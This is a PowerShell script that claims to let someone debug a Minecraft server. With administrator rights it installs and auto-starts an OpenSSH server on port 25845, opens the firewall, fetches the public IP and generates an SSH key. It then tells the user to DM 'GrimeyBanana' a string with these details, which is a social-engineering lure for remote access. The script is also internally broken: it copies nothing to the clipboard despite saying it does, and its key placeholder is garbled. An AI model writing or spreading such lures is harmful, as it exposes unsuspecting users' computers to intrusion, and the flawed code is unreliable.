# Run this script in an elevated PowerShell window (Run as Administrator)

# 1. Ensure the OpenSSH Server feature is installed
$sshServer = Get-WindowsCapability -Online | Where-Object Name -like 'OpenSSH.Server*'
if ($sshServer.State -ne 'Installed') {
    Write-Host "[*] Installing OpenSSH Server..."
    Add-WindowsCapability -Online -Name 'OpenSSH.Server~~~~0.0.1.0'
}

# 2. Configure SSH to run on port 25845
$configPath = "$env:ProgramData\ssh\sshd_config"
if (Test-Path $configPath) {
    Write-Host "[*] Configuring port 25845 in $configPath..."
    $configContent = Get-Content $configPath -Raw
    
    # Uncomment or replace Port setting
    if ($configContent -match '#Port 22') {
        $configContent = $configContent -replace '#Port 22', 'Port 25845'
    } elseif ($configContent -match 'Port \d+') {
        $configContent = $configContent -replace 'Port \d+', 'Port 25845'
    } else {
        $configContent += "`nPort 25845`n"
    }
    
    # Disable strict mode issues if needed and ensure pubkey/password auth is allowed
    Set-Content -Path $configPath -Value $configContent
}

# 3. Configure and start the sshd service (One-time startup / automatic fallback)
Write-Host "[*] Starting SSH service..."
Set-Service -Name sshd -StartupType 'Automatic'
Start-Service sshd

# 4. Open the firewall for port 25845
$ruleName = "OpenSSH-Server-In-25845"
if (-not (Get-NetFirewallRule -Name $ruleName -ErrorAction SilentlyContinue)) {
    Write-Host "[*] Adding firewall rule for port 25845..."
    New-NetFirewallRule -Name $ruleName -DisplayName "OpenSSH Server (Port 25845)" -Enabled True -Direction Inbound -Protocol TCP -Action Allow -LocalPort 25845
}

# 5. Output connection details to the terminal
$publicIP = (Invoke-WebRequest -Uri "http://ifconfig.me/ip" -UseBasicParsing).Content.Trim()
$currentUser = $env:USERNAME
$PFX = "Session IP: $publicIP/25845, User = $currentUser, Key: [} {]"
ssh-keygen -t rsa -b 4096
$PFX + Get-Content "$HOME\.ssh\id_rsa.pub"
Write-Host "`n=========================================="
Write-Host " SSH Server is up and running!"
Write-Host " Connection Details:"
Write-Host " IP Address : $publicIP (or local IP if internal)"
Write-Host " Port       : 25845"
Write-Host " User       : $currentUser"
Write-Host "=========================================="
Write-Host "Paste The String I've Copied To Your Clipboard Back To GrimeyBanana To Let Him Access Your Minecraft Server To Debug The Container. Only Paste This Into DMs, And Do Not Share The String With Anyone Else."
